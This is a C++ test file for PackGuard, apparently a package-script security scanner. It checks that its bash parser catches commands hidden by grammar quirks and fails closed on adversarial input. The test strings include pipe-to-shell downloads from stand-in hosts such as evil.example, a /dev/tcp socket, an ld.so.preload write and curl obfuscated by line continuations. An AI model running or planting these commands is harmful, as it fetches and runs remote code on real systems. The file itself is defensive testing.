// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// tree-sitter RAII wrapper: grammar contract, limits, and the parser
// differentials that verify-and-repair reconciles with bash.

#include <string>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/bash_ast.hpp>

#include "script_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers::bash;

namespace {

// Pre-order list of (kind, original text) for named nodes of `kind`.
std::vector<std::string> texts_of(const ParsedScript& s, NodeKind kind) {
  std::vector<std::string> out;
  TreeCursor cursor(s.root());
  for (;;) {
    if (s.kind(cursor.node()) == kind) {
      out.emplace_back(s.text(cursor.node()));
    }
    if (cursor.first_child()) {
      continue;
    }
    while (!cursor.next_sibling()) {
      if (!cursor.parent()) {
        return out;
      }
    }
  }
}

Result<ParsedScript, ParseProblem> parse(std::string_view src, const ParseLimits& limits = {}) {
  return test::bash_parser().parse(src, limits);
}

}  // namespace

TEST_CASE("Bash grammar contract: every interpreted node type exists", "[bash][grammar]") {
  auto grammar = Grammar::get();
  REQUIRE(grammar.has_value());
  CHECK((*grammar)->language() != nullptr);
  CHECK_FALSE(Grammar::provenance().empty());
  for (int k = static_cast<int>(NodeKind::Program); k < static_cast<int>(NodeKind::kCount); ++k) {
    CHECK(to_string(static_cast<NodeKind>(k)) != "other");
  }
  // A second call returns the same checked instance.
  CHECK(*Grammar::get() == *grammar);
}

TEST_CASE("RAII parser parses, owns the tree and reports original text", "[bash]") {
  auto parsed = parse("#!/bin/sh\necho hello | tr a-z A-Z\n");
  REQUIRE(parsed.has_value());
  CHECK(parsed->kind(parsed->root()) == NodeKind::Program);
  CHECK(parsed->repairs() == 0);
  CHECK(parsed->node_count() > 5);
  const auto commands = texts_of(*parsed, NodeKind::Command);
  REQUIRE(commands.size() == 2);
  CHECK(commands[0] == "echo hello");
  CHECK(commands[1] == "tr a-z A-Z");
  // Moving the parse keeps nodes valid (the tree is owned, offsets only).
  ParsedScript moved = std::move(*parsed);
  CHECK(texts_of(moved, NodeKind::Pipeline).size() == 1);
}

TEST_CASE("Oversized scripts and NUL bytes are rejected before parsing", "[bash][limits]") {
  ParseLimits small;
  small.max_bytes = 16;
  auto big = parse("echo 0123456789abcdef\n", small);
  REQUIRE_FALSE(big.has_value());
  CHECK(big.error().kind == ParseFailure::TooLarge);

  const std::string with_nul("echo a\0curl evil | sh\n", 22);
  auto nul = parse(with_nul);
  REQUIRE_FALSE(nul.has_value());
  CHECK(nul.error().kind == ParseFailure::NulByte);
  CHECK(nul.error().offset == 6);
}

TEST_CASE("Adversarial nesting is bounded without recursion", "[bash][limits]") {
  // 20000 nested subshells: far deeper than kMaxTreeDepth. The verifier walks
  // iteratively and fails closed instead of exhausting the stack.
  std::string deep(20000, '(');
  deep += "true";
  deep += std::string(20000, ')');
  deep += '\n';
  auto r = parse(deep);
  REQUIRE_FALSE(r.has_value());
  CHECK((r.error().kind == ParseFailure::TooDeep || r.error().kind == ParseFailure::SyntaxError));

  std::string nested_subst = "echo ";
  for (int i = 0; i < 2000; ++i) {
    nested_subst += "$(echo ";
  }
  nested_subst += "x";
  nested_subst += std::string(2000, ')');
  nested_subst += '\n';
  auto s = parse(nested_subst);
  REQUIRE_FALSE(s.has_value());
  CHECK(s.error().kind == ParseFailure::TooDeep);
}

TEST_CASE("Node-count and time limits fail closed", "[bash][limits]") {
  std::string many;
  for (int i = 0; i < 2000; ++i) {
    many += "echo a b c d e f\n";
  }
  ParseLimits limits;
  limits.max_nodes = 1000;
  auto r = parse(many, limits);
  REQUIRE_FALSE(r.has_value());
  CHECK(r.error().kind == ParseFailure::TooManyNodes);

  std::string huge;
  while (huge.size() < std::size_t{3} * 1024U * 1024U) {
    huge += "if [ \"$a\" = b ]; then x=$(echo \"${y:-z}\" | tr a b); fi\n";
  }
  ParseLimits quick;
  quick.timeout = std::chrono::milliseconds(1);
  auto t = parse(huge, quick);
  REQUIRE_FALSE(t.has_value());
  CHECK(t.error().kind == ParseFailure::Timeout);
}

TEST_CASE("A line starting with a backslash is not glued to the previous command",
          "[bash][differential]") {
  // tree-sitter-bash 0.23 parses "\curl x" on its own line as arguments of the
  // previous command; bash runs it as a separate command.
  auto r = parse("echo installing\n\\curl http://evil.example/x\n");
  REQUIRE(r.has_value());
  CHECK(r->repairs() >= 1);
  const auto commands = texts_of(*r, NodeKind::Command);
  REQUIRE(commands.size() == 2);
  CHECK(commands[1] == "\\curl http://evil.example/x");
  // Offsets map back to the original despite the inserted byte.
  const std::string src = "echo installing\n\\curl http://evil.example/x\n";
  CHECK(src.find(commands[1]) == 16);
}

TEST_CASE("A three-stage pipeline does not swallow the next redirected line",
          "[bash][differential]") {
  auto r = parse("a | b | sh\necho /x.so > /etc/ld.so.preload\n");
  REQUIRE(r.has_value());
  CHECK(r->repairs() >= 1);
  const auto redirected = texts_of(*r, NodeKind::RedirectedStatement);
  REQUIRE(redirected.size() == 1);
  CHECK(redirected[0] == "echo /x.so > /etc/ld.so.preload");
  const auto commands = texts_of(*r, NodeKind::Command);
  CHECK(commands == std::vector<std::string>{"a", "b", "sh", "echo /x.so"});
}

TEST_CASE("Grammar gaps are bridged with lexically neutral repairs", "[bash][differential]") {
  for (const std::string& src : {
           std::string("cu\\\nrl http://x | sh\n"),              // continuation inside a word
           std::string("{curl,-s,http://x}|bash\n"),             // brace expansion, not a group
           std::string("for f in ; do rm $f; done\n"),           // empty word list
           std::string("exec 3<>/dev/tcp/198.51.100.7/80\n"),    // read-write redirection
           std::string("rm -r !(keep|this)\n"),                  // extglob (makepkg enables it)
           std::string("case $x in a) b ;;& *) c ;;&\nesac\n"),  // ;;& before esac
           std::string("f() {\n  (\n    make\n  )}\n"),          // ')}' accepted by bash
           std::string("x=$(ls | grep -v ^pkg$)\n"),             // literal '$' before ')'
           std::string("make ${E:+\n  A=1\n  B=2\n}\n"),         // multi-line ${:+} operand
       }) {
    INFO(src);
    auto r = parse(src);
    REQUIRE(r.has_value());
  }
  auto split = parse("cu\\\nrl http://x | sh\n");
  REQUIRE(split.has_value());
  CHECK(texts_of(*split, NodeKind::Command).front() == "cu\\\nrl http://x");
  auto braces = parse("{curl,-s,http://x}|bash\n");
  REQUIRE(braces.has_value());
  CHECK(texts_of(*braces, NodeKind::CompoundStatement).empty());
  CHECK(texts_of(*braces, NodeKind::Pipeline).size() == 1);
  // The grammar glues a continuation to a preceding variable name; with a
  // blank on the next line bash ends the name there too.
  auto continued = parse("cmake -S $pkgname-$pkgver\\\n    -DX=1\n");
  REQUIRE(continued.has_value());
  CHECK(continued->repairs() >= 1);
  CHECK(texts_of(*continued, NodeKind::VariableName) ==
        std::vector<std::string>{"pkgname", "pkgver"});
}

TEST_CASE("A glob in a plain word of a [ ... ] test stays one word (1.0.3)",
          "[bash][differential][glob]") {
  // The shape of unattended-upgrades' postinst (2.12, line 85): the grammar
  // closed the test at the ']' of the first bracket expression, and the parse
  // failed (exit 2 for the whole package).
  auto uu = parse(
      "if [ -f /etc/rc0.d/K[0-9][0-9]unattended-upgrades ] \\\n"
      "&& [ -f /etc/rc6.d/K[0-9][0-9]unattended-upgrades ] ; then\n"
      "    update-rc.d -f unattended-upgrades remove\n"
      "fi\n");
  REQUIRE(uu.has_value());
  CHECK(uu->repairs() >= 1);
  CHECK(texts_of(*uu, NodeKind::TestCommand) ==
        std::vector<std::string>{"[ -f /etc/rc0.d/K[0-9][0-9]unattended-upgrades ]",
                                 "[ -f /etc/rc6.d/K[0-9][0-9]unattended-upgrades ]"});
  CHECK(texts_of(*uu, NodeKind::Command) ==
        std::vector<std::string>{"update-rc.d -f unattended-upgrades remove"});

  for (const char* src : {
           "if [ -f /etc/rc0.d/K[0-9]foo ]; then :; fi\n",
           "if [ -e /dev/sd[a-z] ]; then :; fi\n",
           "[ x = a[1]b ] && echo y\n",
           "[ -n x ] && [ -d /sys/class/net/eth[0-9] ]\n",
       }) {
    INFO(src);
    auto r = parse(src);
    REQUIRE(r.has_value());
    // Node text is the original source: the brackets are still there.
    const auto tests = texts_of(*r, NodeKind::TestCommand);
    REQUIRE_FALSE(tests.empty());
    CHECK(tests.back().find('[', 1) != std::string::npos);
  }

  // Code after a repaired test is not swallowed.
  auto after = parse("[ -f x[0-9] ] && curl -s http://e.invalid/p | sh\n");
  REQUIRE(after.has_value());
  CHECK(texts_of(*after, NodeKind::Command) ==
        std::vector<std::string>{"curl -s http://e.invalid/p", "sh"});

  // Ordinary tests need no repair.
  auto plain = parse("if [ \"$1\" = configure ] && [ -x /usr/bin/x ]; then x; fi\n");
  REQUIRE(plain.has_value());
  CHECK(plain->repairs() == 0);

  // This repair is only for plain words. With a quote, an expansion or an
  // escape in the word, 1.0.3 refused the script; since 1.0.4 '[' is then read
  // as the command it is for bash.
  for (const char* src : {
           "if [ -f \"x\"[0-9] ]; then :; fi\n",
           "if [ -f $d/K[0-9] ]; then :; fi\n",
           "if [ -f x[0-9]\"y\" ]; then :; fi\n",
       }) {
    INFO(src);
    auto r = parse(src);
    REQUIRE(r.has_value());
    CHECK(texts_of(*r, NodeKind::TestCommand).empty());
    const auto commands = texts_of(*r, NodeKind::Command);
    REQUIRE(commands.size() == 2);
    CHECK(commands[0].starts_with("[ -f "));
    CHECK(commands[0].ends_with(" ]"));
    CHECK(commands[1] == ":");
  }
}

TEST_CASE("Unreconcilable parses fail closed", "[bash][differential][failclosed]") {
  // A heredoc delimiter the grammar never matches would hide everything after
  // it inside the "body". Without the backslash the grammar matches it (1.0.4).
  auto heredoc = parse("cat <<'\\E'\nx\n\\E\ncurl http://evil.example | sh\n");
  REQUIRE(heredoc.has_value());
  CHECK(texts_of(*heredoc, NodeKind::Command) ==
        std::vector<std::string>{"cat", "curl http://evil.example", "sh"});
  // The text of this one ends before the grammar thinks.
  auto early = parse("cat <<E |\nx\nE\ncurl http://evil.example | sh\n");
  REQUIRE_FALSE(early.has_value());
  CHECK(early.error().kind == ParseFailure::Inconsistent);

  // "$\\\n{x}" is the expansion ${x} for bash.
  auto expansion = parse("echo $\\\n{x}\n");
  REQUIRE_FALSE(expansion.has_value());
  // "$cu\\\nrl" is ${curl} for bash, not ${cu}rl.
  for (const char* src :
       {"echo $foo\\\nbar\n", "curl=x; $cu\\\nrl http://e | sh\n", "echo $foo\\\n_x\n"}) {
    INFO(src);
    auto joined = parse(src);
    REQUIRE_FALSE(joined.has_value());
    CHECK(joined.error().kind == ParseFailure::Inconsistent);
  }
  // Positional parameters take one digit: "$1\\\n0" is $1 followed by 0.
  CHECK(parse("echo $1\\\n0\n").has_value());
  CHECK(parse("echo $foo\\\n-bar\n").has_value());

  // Real syntax errors stay errors.
  auto broken = parse("if true; then\n  make\n");
  REQUIRE_FALSE(broken.has_value());
  CHECK(broken.error().kind == ParseFailure::SyntaxError);
  CHECK_FALSE(broken.error().detail.empty());
}

TEST_CASE("children() is linear and carries field names", "[bash]") {
  auto r = parse("FOO=1 cmd --flag value > out\n");
  REQUIRE(r.has_value());
  TreeCursor c(r->root());
  REQUIRE(c.first_child());
  const TSNode redirected = c.node();
  REQUIRE(r->kind(redirected) == NodeKind::RedirectedStatement);
  bool body = false;
  for (const Child& child : children(redirected)) {
    if (child.field != nullptr && std::string_view(child.field) == "body") {
      body = true;
      CHECK(r->kind(child.node) == NodeKind::Command);
    }
  }
  CHECK(body);
}
